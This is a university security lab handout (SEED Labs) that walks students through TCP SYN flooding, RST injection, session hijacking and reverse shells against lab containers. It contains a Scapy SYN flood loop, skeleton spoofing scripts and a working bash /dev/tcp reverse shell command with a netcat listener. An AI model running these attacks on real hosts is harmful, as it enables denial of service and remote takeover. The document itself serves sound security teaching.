SEEDLabs–TCP/IPAttackLab 1
TCP/IP Attack Lab
Copyright©2018-2020 byWenliangDu.
ThisworkislicensedunderaCreativeCommonsAttribution-NonCommercial-ShareAlike4.0International
License. If you remix, transform, or build upon the material, this copyright notice must be left intact, or
reproducedinawaythatisreasonabletothemediuminwhichtheworkisbeingre-published.
1 Overview
The learning objective of this lab is for students to gain first-hand experience on vulnerabilities, as well
as on attacks against these vulnerabilities. Wise people learn from mistakes. In security education, we
studymistakesthatleadtosoftwarevulnerabilities. Studyingmistakesfromthepastnotonlyhelpstudents
understand why systems are vulnerable, why a seemly-benign mistake can turn into a disaster, and why
manysecuritymechanismsareneeded. Moreimportantly,italsohelpsstudentslearnthecommonpatterns
of vulnerabilities, so they can avoid making similar mistakes in the future. Moreover, using vulnerabilities
ascasestudies,studentscanlearntheprinciplesofsecuredesign,secureprogramming,andsecuritytesting.
The vulnerabilities in the TCP/IP protocols represent a special genre of vulnerabilities in protocol de-
signsandimplementations;theyprovideaninvaluablelessonastowhysecurityshouldbedesignedinfrom
thebeginning,ratherthanbeingaddedasanafterthought. Moreover,studyingthesevulnerabilitieshelpstu-
dents understand the challenges of network security and why many network security measures are needed.
Inthislab,studentswillconductseveralattacksonTCP.Thislabcoversthefollowingtopics:
• TheTCPprotocol
• TCPSYNfloodattack,andSYNcookies
• TCPresetattack
• TCPsessionhijackingattack
• Reverseshell
• AspecialtypeofTCPattack,theMitnickattack,iscoveredinaseparatelab.
Readingsandvideos. DetailedcoverageoftheTCPattackscanbefoundinthefollowing:
• Chapter 16 of the SEED Book, Computer & Internet Security: A Hands-on Approach, 2nd Edition,
byWenliangDu. Seedetailsathttps://www.handsonsecurity.net.
• Section6oftheSEEDLecture,InternetSecurity: AHands-onApproach,byWenliangDu. Seedetails
athttps://www.handsonsecurity.net/video.html.
Labenvironment. ThislabhasbeentestedontheSEEDUbuntu20.04VM.Youcandownloadapre-built
imagefromtheSEEDwebsite,andruntheSEEDVMonyourowncomputer. However,mostoftheSEED
labscanbeconductedonthecloud,andyoucanfollowourinstructiontocreateaSEEDVMonthecloud.
2 Lab Environment
Inthislab,weneedtohaveatleastthreemachines. Weusecontainerstosetupthelabenvironment. Figure1
depicts the lab setup. We will use the attacker container to launch attacks, while using the other three
containersasthevictimandusermachines. WeassumeallthesemachinesareonthesameLAN.Students
canalsousethreevirtualmachinesforthislab,butitwillbemuchmoreconvenienttousecontainers.

SEEDLabs–TCP/IPAttackLab
2
Network: 10.9.0.0/24
|     |     |          |     |        | `   |          | `   |          | `   |
| --- | --- | -------- | --- | ------ | --- | -------- | --- | -------- | --- |
|     |     | Attacker |     | Host A |     | Host B   |     | Host C   |     |
|     |     | 10.9.0.1 |     |        |     | 10.9.0.6 |     | 10.9.0.7 |     |
10.9.0.5
|     |     |     |     | Figure1: | Labenvironmentsetup |     |     |     |     |
| --- | --- | --- | --- | -------- | ------------------- | --- | --- | --- | --- |
2.1 ContainerSetupandCommands
PleasedownloadtheLabsetup.zipfiletoyourVMfromthelab’swebsite,unzipit,entertheLabsetup
folder,andusethedocker-compose.ymlfiletosetupthelabenvironment. Detailedexplanationofthe
Dockerfile
content in this file and all the involved can be found from the user manual, which is linked
to the website of this lab. If this is the first time you set up a SEED lab environment using containers, it is
veryimportantthatyoureadtheusermanual.
Inthefollowing,welistsomeofthecommonlyusedcommandsrelatedtoDockerandCompose. Since
wearegoingtousethesecommandsveryfrequently,wehavecreatedaliasesfortheminthe.bashrcfile
(inourprovidedSEEDUbuntu20.04VM).
| $ docker-compose |     |         | build   | # Build             | the container |           | image |     |     |
| ---------------- | --- | ------- | ------- | ------------------- | ------------- | --------- | ----- | --- | --- |
| $ docker-compose |     |         | up      | # Start             | the container |           |       |     |     |
| $ docker-compose |     |         | down    | # Shut              | down the      | container |       |     |     |
| // Aliases       |     | for the | Compose | commands            | above         |           |       |     |     |
| $ dcbuild        |     |         | # Alias | for: docker-compose |               | build     |       |     |     |
| $ dcup           |     |         | # Alias | for: docker-compose |               | up        |       |     |     |
| $ dcdown         |     |         | # Alias | for: docker-compose |               | down      |       |     |     |
All the containers will be running in the background. To run commands on a container, we often need
to get a shell on that container. We first need to use the "docker ps" command to find out the ID of
thecontainer,andthenuse"docker exec"tostartashellonthatcontainer. Wehavecreatedaliasesfor
theminthe.bashrcfile.
$ dockps // Alias for: docker ps --format "{{.ID}} {{.Names}}"
| $ docksh | <id> |     | // Alias | for: | docker exec | -it | <id> /bin/bash |     |     |
| -------- | ---- | --- | -------- | ---- | ----------- | --- | -------------- | --- | --- |
// The following example shows how to get a shell inside hostC
$ dockps
| b1004832e275 |     | hostA-10.9.0.5 |     |     |     |     |     |     |     |
| ------------ | --- | -------------- | --- | --- | --- | --- | --- | --- | --- |
| 0af4ea7a3e2e |     | hostB-10.9.0.6 |     |     |     |     |     |     |     |
| 9652715c8e0a |     | hostC-10.9.0.7 |     |     |     |     |     |     |     |
| $ docksh     | 96  |                |     |     |     |     |     |     |     |
root@9652715c8e0a:/#

SEEDLabs–TCP/IPAttackLab 3
// Note: If a docker command requires a container ID, you do not need to
// type the entire ID string. Typing the first few characters will
// be sufficient, as long as they are unique among all the containers.
If you encounter problems when setting up the lab environment, please read the “Common Problems”
sectionofthemanualforpotentialsolutions.
2.2 AbouttheAttackerContainer
In this lab, we can either use the VM or the attacker container as the attacker machine. If you look at
the Docker Compose file, you will see that the attacker container is configured differently from the other
containers.
• Shared folder. When we use the attacker container to launch attacks, we need to put the attacking
codeinsidetheattackercontainer. CodeeditingismoreconvenientinsidetheVMthanincontainers,
because we can use our favorite editors. In order for the VM and container to share files, we have
created a shared folder between the VM and the container using the Docker volumes. If you look
at the Docker Compose file, you will find out that we have added the following entry to some of the
containers. It indicates mounting the ./volumes folder on the host machine (i.e., the VM) to the
/volumes folder inside the container. We will write our code in the ./volumes folder (on the
VM),sotheycanbeusedinsidethecontainers.
volumes:
- ./volumes:/volumes
• Host mode. In this lab, the attacker needs to be able to sniff packets, but running sniffer programs
inside a container has problems, because a container is effectively attached to a virtual switch, so it
canonlyseeitsowntraffic,anditisnevergoingtoseethepacketsamongothercontainers. Tosolve
thisproblem,weusethehostmodefortheattackercontainer. Thisallowstheattackercontainerto
seeallthetraffics. Thefollowingentryusedontheattackercontainer:
network_mode: host
When a container is in the host mode, it sees all the host’s network interfaces, and it even has the
same IP addresses as the host. Basically, it is put in the same network namespace as the host VM.
However, the container is still a separate machine, because its other namespaces are still different
fromthehost.
2.3 TheseedAccount
In this lab, we need to telnet from one containter to another. We have already created an account called
seedinsideallthecontainers. Itspasswordisdees. Youcantelnetintothisaccount.
3 Task 1: SYN Flooding Attack
SYNfloodisaformofDoSattackinwhichattackerssendmanySYNrequeststoavictim’sTCPport,but
the attackers have no intention to finish the 3-way handshake procedure. Attackers either use spoofed IP
address or do not continue the procedure. Through this attack, attackers can flood the victim’s queue that

SEEDLabs–TCP/IPAttackLab
4
|     | Client |     | Server | Attacker |     | Server |
| --- | ------ | --- | ------ | -------- | --- | ------ |
1
2
|     | 3   |     |     |     | Random |     |
| --- | --- | --- | --- | --- | ------ | --- |
IPs
(a) TCP 3-way Handshake
(b) SYN Flooding Attack
Figure2: SYNFloodingAttack
isusedforhalf-openedconnections,i.e. theconnectionsthathasfinishedSYN,SYN-ACK,buthasnotyet
gotten a final ACK back. When this queue is full, the victim cannot take any more connection. Figure 2
illustratestheattack.
The size of the queue has a system-wide setting. In Ubuntu OSes, we can check the setting using the
following command. The OS sets this value based on the amount of the memory the system has: the more
memorythemachinehas,thelargerthisvaluewillbe.
| # sysctl                     | net.ipv4.tcp_max_syn_backlog |     |       |     |     |     |
| ---------------------------- | ---------------------------- | --- | ----- | --- | --- | --- |
| net.ipv4.tcp_max_syn_backlog |                              |     | = 128 |     |     |     |
We can use command "netstat -nat" to check the usage of the queue, i.e., the number of half-
opened connection associated with a listening port. The state for such connections is SYN-RECV. If the
3-wayhandshakeisfinished,thestateoftheconnectionswillbeESTABLISHED.
SYN Cookie Countermeasure: By default, Ubuntu’s SYN flooding countermeasure is turned on. This
mechanism is called SYN cookie. It will kick in if the machine detects that it is under the SYN flood-
ing attack. In our victim server container, we have already turned it off (see the sysctls entry in the
docker-compose.ymlfile). Wecanusethefollowingsysctlcommandtoturnitonandoff:
| # sysctl | -a | grep                    | syncookies | (Display | the       | SYN cookie  | flag) |
| -------- | ---------------------------- | ---------- | -------- | --------- | ----------- | ----- |
| # sysctl | -w net.ipv4.tcp_syncookies=0 |            |          | (turn off | SYN cookie) |       |
| # sysctl | -w net.ipv4.tcp_syncookies=1 |            |          | (turn on  | SYN cookie) |       |
To be able to use sysctl to change the system variables inside a container, the container needs to be
configured with the "privileged: true" entry (which is the case for our victim server). Without
this setting, if we run the above command, we will see the following error message. The container is not
giventheprivilegetomakethechange.
| # sysctl | -w net.ipv4.tcp_syncookies=1 |     |     |     |     |     |
| -------- | ---------------------------- | --- | --- | --- | --- | --- |
sysctl: setting key "net.ipv4.tcp_syncookies": Read-only file system

SEEDLabs–TCP/IPAttackLab
5
| 3.1 Task1.1: | LaunchingtheAttackUsingPython |     |     |     |     |
| ------------ | ----------------------------- | --- | --- | --- | --- |
WeprovideaPythonprogramcalledsynflood.py,butwehaveintentionallyleftoutsomeessentialdata
in the code. This code sends out spoofed TCP SYN packets, with randomly generated source IP address,
source port, and sequence number. Students should finish the code and then use it to launch the attack on
thetargetmachine:
| #!/bin/env     | python3            |               |     |     |     |
| -------------- | ------------------ | ------------- | --- | --- | --- |
| from scapy.all | import             | IP, TCP, send |     |     |     |
| from ipaddress | import             | IPv4Address   |     |     |     |
| from random    | import getrandbits |               |     |     |     |
ip = IP(dst="*.*.*.*")
| tcp = TCP(dport=**, | flags=’S’) |     |     |     |     |
| ------------------- | ---------- | --- | --- | --- | --- |
pkt = ip/tcp
while True:
| pkt[IP].src    | =       | str(IPv4Address(getrandbits(32))) |            | # source | iP  |
| -------------- | ------- | --------------------------------- | ---------- | -------- | --- |
| pkt[TCP].sport | =       | getrandbits(16)                   | # source   | port     |     |
| pkt[TCP].seq   | =       | getrandbits(32)                   | # sequence | number   |     |
| send(pkt,      | verbose | = 0)                              |            |          |     |
Lettheattackrunforatleastoneminute,thentrytotelnetintothevictimmachine,andseewhetheryou
cansucceed. Verylikelythatyourattackwillfail. Multipleissuescancontributetothefailureoftheattack.
Theyarelistedinthefollowingwithguidelinesonhowtoaddressthem.
| • TCPcacheissue: | SeeNoteAbelow. |     |     |     |     |
| ---------------- | -------------- | --- | --- | --- | --- |
• VirtualBoxissue: IfyouaredoingtheattackfromoneVMagainstanotherVM,insteadofusingour
container setup, please see Note B below. This is not an issue if you are doing the attack using the
containersetup.
• TCP retransmission issue: After sending out the SYN+ACK packet, the victim machine will wait
for the ACK packet. If it does not come in time, TCP will retransmit the SYN+ACK packet. How
manytimesitwillretransmitdependsonthefollowingkernelparameters(bydefault,itsvalueis5):
| # sysctl                    | net.ipv4.tcp_synack_retries |     |     |     |     |
| --------------------------- | --------------------------- | --- | --- | --- | --- |
| net.ipv4.tcp_synack_retries |                             | = 5 |     |     |     |
Afterthese5retransmissions,TCPwillremovethecorrespondingitemfromthehalf-openconnection
queue. Every time when an item is removed, a slot becomes open. Your attack packets and the
legitimatetelnetconnectionrequestpacketswillfightforthisopening. OurPythonprogrammaynot
be fast enough, and can thus lose to the legitimate telnet packet. To win the competition, we can
runmultipleinstancesoftheattackprograminparallel. Pleasetrythisapproachandseewhetherthe
success rate can be improved. How many instances should you run to achieve a reasonable success
rate?
• The size of the queue: How many half-open connections can be stored in the queue can affect the
successrateoftheattack. Thesizeofthequeuebeadjustedusingthefollowingcommand:
| # sysctl | -w net.ipv4.tcp_max_syn_backlog=80 |     |     |     |     |
| -------- | ---------------------------------- | --- | --- | --- | --- |

SEEDLabs–TCP/IPAttackLab 6
While the attack is ongoing, you can run one of the following commands on the victim container to
see how many items are in the queue. It should be noted that one fourth of the space in the queue is
reservedfor“provendestinations”(seeNoteAbelow), soifwesetthesizeto80, itsactualcapacity
isabout60.
$ netstat -tna | grep SYN_RECV | wc -l
$ ss -n state syn-recv sport = :23 | wc -l
Please reduce the size of the half-open connection queue on the victim server, and see whether your
successratecanimprove.
Note A: A kernel mitigation mechanism. On Ubuntu 20.04, if machine X has never made a TCP con-
nection to the victim machine, when the SYN flooding attack is launched, machine X will not be able to
telnetintothevictimmachine. However,ifbeforetheattack,machineXhasalreadymadeatelnet(orTCP
connection)tothevictimmachine,thenXseemstobe“immune”totheSYNfloodingattack,andcansuc-
cessfully telnet to the victim machine during the attack. It seems that the victim machine remembers past
successful connections, and uses this memory when establishing future connections with the “returning”
client. ThisbehaviordoesnotexistinUbuntu16.04andearlierversions.
This is due to a mitigation of the kernel: TCP reserves one fourth of the backlog queue for “proven
destinations”ifSYNCookiesaredisabled. AftermakingaTCPconnectionfrom10.9.0.6totheserver
10.9.0.5, we can see that the IP address 10.9.0.6 is remembered (cached) by the server, so they
will be using the reserved slots when connections come from them, and will thus not be affected by the
SYNfloodingattack. Toremovetheeffectofthismitigationmethod,wecanrunthe"ip tcp metrics
flush"commandontheserver.
# ip tcp_metrics show
10.9.0.6 age 140.552sec cwnd 10 rtt 79us rttvar 40us source 10.9.0.5
# ip tcp_metrics flush
NoteB:RSTpackets. IfyouaredoingthistaskusingtwoVMs,i.e.,launchingtheattackfromoneVM
againstanotherVM,insteadofattackingacontainer,fromtheWireshark,youwillnoticemanyRSTpackets
(reset). Initially, we thought that the packets were generated from the recipient of the SYN+ACK packet,
butitturnsouttheyaregeneratedbytheNATserverinoursetup.
AnytrafficgoingoutoftheVMinourlabsetupwillgothroughtheNATserverprovidedbyVirtualBox.
ForTCP,NATcreatesaddresstranslationentriesbasedontheSYNpacket. Inourattack,theSYNpackets
generatedbytheattackerdidnotgothroughtheNAT(bothattackerandvictimsarebehindtheNAT),sono
NATentrywascreated. WhenthevictimsendsSYN+ACKpacketbacktothesourceIP(whichisrandomly
generatedbytheattacker),thispacketwillgooutthroughtheNAT,butbecausethereisnopriorNATentry
forthisTCPconnection,NATdoesnotknowwhattodo,soitsendsaTCPRSTpacketbacktothevictim.
RSTpacketscausethevictimtoremovethedatafromthehalf-openconnectionqueue. Therefore,while
wearetryingfillupthisqueuewiththeattack,VirtualBoxhelpsthevictimtoremoveourrecordsfromthe
queue. ItbecomesacompetitionbetweenourcodeandtheVirtualBox.
3.2 Task1.2: LaunchtheAttackUsingC
OtherthantheTCPcacheissue,alltheissuesmentionedinTask1.1canberesolvedifwecansendspoofed
SYN packets fast enough. We can achieve that using C. We provide a C program called synflood.c in

SEEDLabs–TCP/IPAttackLab
7
thelabsetup. PleasecompiletheprogramontheVMandthenlaunchtheattackonthetargetmachine.
| // Compile | the         | code on    | the host | VM       |           |
| ---------- | ----------- | ---------- | -------- | -------- | --------- |
| $ gcc      | -o synflood | synflood.c |          |          |           |
| // Launch  | the attack  | from       | the      | attacker | container |
| # synflood | 10.9.0.5    | 23         |          |          |           |
Beforelaunchingtheattack,pleaserestorethequeuesizetoitsoriginalvalue. Pleasecomparetheresults
withtheoneusingthePythonprogram,andexplainthereasonbehindthedifference.
| 3.3 Task1.3: | EnabletheSYNCookieCountermeasure |     |     |     |     |
| ------------ | -------------------------------- | --- | --- | --- | --- |
PleaseenabletheSYNcookiemechanism,andrunyourattacksagain,andcomparetheresults.
| 4 Task | 2: TCP | RST | Attacks | on telnet | Connections |
| ------ | ------ | --- | ------- | --------- | ----------- |
The TCP RST Attack can terminate an established TCP connection between two victims. For example, if
there is an established telnet connection (TCP) between two users A and B, attackers can spoof a RST
packetfromAtoB,breakingthisexistingconnection. Tosucceedinthisattack,attackersneedtocorrectly
constructtheTCPRSTpacket.
Inthistask,youneedtolaunchaTCPRSTattackfromtheVMtobreakanexistingtelnetconnection
betweenAandB,whicharecontainers. Tosimplifythelab,weassumethattheattackerandthevictimare
onthesameLAN,i.e.,theattackercanobservetheTCPtrafficbetweenAandB.
Launching the attack manually. Please use Scapy to conduct the TCP RST attack. A skeleton code is
provided in the following. You need to replace each @@@@ with an actual value (you can get them using
Wireshark):
| #!/usr/bin/env |     | python3 |     |     |     |
| -------------- | --- | ------- | --- | --- | --- |
| from scapy.all |     | import  |     |     |     |
*
| ip = | IP(src="@@@@", | dst="@@@@") |     |     |     |
| ---- | -------------- | ----------- | --- | --- | --- |
tcp = TCP(sport=@@@@, dport=@@@@, flags="@@@@", seq=@@@@, ack=@@@@)
pkt = ip/tcp
ls(pkt)
send(pkt,verbose=0)
Optional: Launching the attack automatically. Students are encouraged to write a program to launch
theattackautomaticallyusingthesniffing-and-spoofingtechnique. Unlikethemanualapproach,wegetall
theparametersfromsniffedpackets,sotheentireattackisautomated. Pleasemakesurethatwhenyouuse
Scapy’ssnifffunction,don’tforgettosettheifaceargument.
| 5 Task | 3: TCP | Session | Hijacking |     |     |
| ------ | ------ | ------- | --------- | --- | --- |
TheobjectiveoftheTCPSessionHijackingattackistohijackanexistingTCPconnection(session)between
two victims by injecting malicious contents into this session. If this connection is a telnet session,
attackers can inject malicious commands (e.g. deleting an important file) into this session, causing the

SEEDLabs–TCP/IPAttackLab
8
|     | Client |     |     |     | Server |
| --- | ------ | --- | --- | --- | ------ |
Attacker
|     |     | Figure3: | TCPSessionHijackingAttack |     |     |
| --- | --- | -------- | ------------------------- | --- | --- |
victimstoexecutethemaliciouscommands. Figure3depictshowtheattackworks. Inthistask,youneedto
demonstratehowyoucanhijackatelnetsessionbetweentwocomputers. Yourgoalistogetthetelnet
servertorunamaliciouscommandfromyou. Forthesimplicityofthetask,weassumethattheattackerand
thevictimareonthesameLAN.
Launching the attack manually. Please use Scapy to conduct the TCP Session Hijacking attack. A
skeleton code is provided in the following. You need to replace each @@@@ with an actual value; you can
useWiresharktofigureoutwhatvalueyoushouldputintoeachfieldofthespoofedTCPpackets.
| #!/usr/bin/env | python3 |     |     |     |     |
| -------------- | ------- | --- | --- | --- | --- |
| from scapy.all | import  |     |     |     |     |
*
| ip = | IP(src="@@@@", | dst="@@@@") |     |     |     |
| ---- | -------------- | ----------- | --- | --- | --- |
tcp = TCP(sport=@@@@, dport=@@@@, flags="@@@@", seq=@@@@, ack=@@@@)
| data = | "@@@@" |     |     |     |     |
| ------ | ------ | --- | --- | --- | --- |
pkt = ip/tcp/data
ls(pkt)
send(pkt,verbose=0)
Optional: Launching the attack automatically. Students are encouraged to write a program to launch
theattackautomaticallyusingthesniffing-and-spoofingtechnique. Unlikethemanualapproach,wegetall
theparametersfromsniffedpackets,sotheentireattackisautomated. Pleasemakesurethatwhenyouuse
Scapy’ssnifffunction,don’tforgettosettheifaceargument.
| 6 Task | 4: Creating | Reverse | Shell using | TCP Session | Hijacking |
| ------ | ----------- | ------- | ----------- | ----------- | --------- |
When attackers are able to inject a command to the victim’s machine using TCP session hijacking, they
are not interested in running one simple command on the victim machine; they are interested in running
many commands. Obviously, running these commands all through TCP session hijacking is inconvenient.
What attackers want to achieve is to use the attack to set up a back door, so they can use this back door to
convenientlyconductfurtherdamages.
Atypicalwaytosetupbackdoorsistorunareverseshellfromthevictimmachinetogivetheattackthe
shellaccesstothevictimmachine. Reverseshellisashellprocessrunningonaremotemachine,connecting
backtotheattacker’smachine. Thisgivesanattackeraconvenientwaytoaccessaremotemachineonceit
hasbeencompromised.

SEEDLabs–TCP/IPAttackLab
9
In the following, we will show how we can set up a reverse shell if we can directly run a command on
thevictimmachine(i.e. theservermachine). IntheTCPsessionhijackingattack,attackerscannotdirectly
runacommandonthevictimmachine, sotheirjobsistorunareverse-shellcommandthroughthesession
hijackingattack. Inthistask,studentsneedtodemonstratethattheycanachievethisgoal.
Tohaveabashshellonaremotemachineconnectbacktotheattacker’smachine,theattackerneedsa
processwaitingforsomeconnectiononagivenport. Inthisexample, wewillusenetcat. Thisprogram
allows us to specify a port number and can listen for a connection on that port. In the following demo, we
showtwowindows,eachoneisfromadifferentmachine. Thetopwindowistheattackmachine10.9.0.1,
which runs netcat (nc for short), listening on port 9090. The bottom window is the victim machine
10.9.0.5, and we type the reverse shell command. As soon as the reverse shell gets executed, the top
windowindicatesthatwegetashell. Thisisareverseshell,i.e.,itrunson10.9.0.5.
+---------------------------------------------------+
| | On 10.9.0.1 | (attcker)  |                  |       | |   |
| ------------- | ---------- | ---------------- | ----- | --- |
| |             |            |                  |       | |   |
| | $ nc -lnv   | 9090       |                  |       | |   |
| | Listening   | on 0.0.0.0 | 9090             |       | |   |
| | Connection  | received   | on 10.9.0.5      | 49382 | |   |
| | $ <--+      | This shell | runs on 10.9.0.5 |       | |   |
| |             |            |                  |       | |   |
+---------------------------------------------------+
+---------------------------------------------------+
| | On 10.9.0.5 | (victim)                    |     |           | |   |
| ------------- | --------------------------- | --- | --------- | --- |
| |             |                             |     |           | |   |
| |$ /bin/bash  | -i > /dev/tcp/10.9.0.1/9090 |     | 0<&1 2>&1 | |   |
| |             |                             |     |           | |   |
+---------------------------------------------------+
Weprovideabriefdescriptiononthereverseshellcommandinthefollowing. Detailedexplanationcan
befoundintheSEEDbook.
• "/bin/bash -i": istandsforinteractive,meaningthattheshellmustbeinteractive(mustprovide
ashellprompt)
"> /dev/tcp/10.9.0.1/9090": Thiscausestheoutput(stdout)oftheshelltoberedirected
•
tothetcpconnectionto10.9.0.1’sport9090. Theoutputstdoutisrepresentedbyfiledescriptor
number1.
• "0<&1": File descriptor 0 represents the standard input (stdin). This causes the stdin for the
shelltobeobtainedfromthetcpconnection.
"2>&1": stderr.
• File descriptor 2 represents standard error This causes the error output to be
redirectedtothetcpconnection.
Insummary,"/bin/bash -i > /dev/tcp/10.9.0.1/9090 0<&1 2>&1"startsabashshell,
withitsinputcomingfromatcpconnection,anditsstandardanderroroutputsbeingredirectedtothesame
tcpconnection.
Inthedemoshownabove,whenthebashshellcommandisexecutedon10.9.0.5,itconnectsback
tothenetcatprocessstartedon10.9.0.1. Thisisconfirmedviathe"Connection received on
10.9.0.5"messagedisplayedbynetcat.

SEEDLabs–TCP/IPAttackLab 10
The description above shows how you can set up a reverse shell if you have the access to the target
machine, which is the telnet server in our setup, but in this task, you do not have such an access. Your
task is to launch an TCP session hijacking attack on an existing telnet session between a user and the
targetserver. Youneedtoinjectyourmaliciouscommandintothehijackedsession,soyoucangetareverse
shellonthetargetserver.
7 Submission
You need to submit a detailed lab report, with screenshots, to describe what you have done and what you
have observed. You also need to provide explanation to the observations that are interesting or surprising.
Please also list the important code snippets followed by explanation. Simply attaching code without any
explanationwillnotreceivecredits.
Acknowledgment
IwouldliketothankCSender(GitHubID),EricDong,andChaoGong,fortheirsuggestionsonimproving
theSYNfloodingattacktaskinthislab.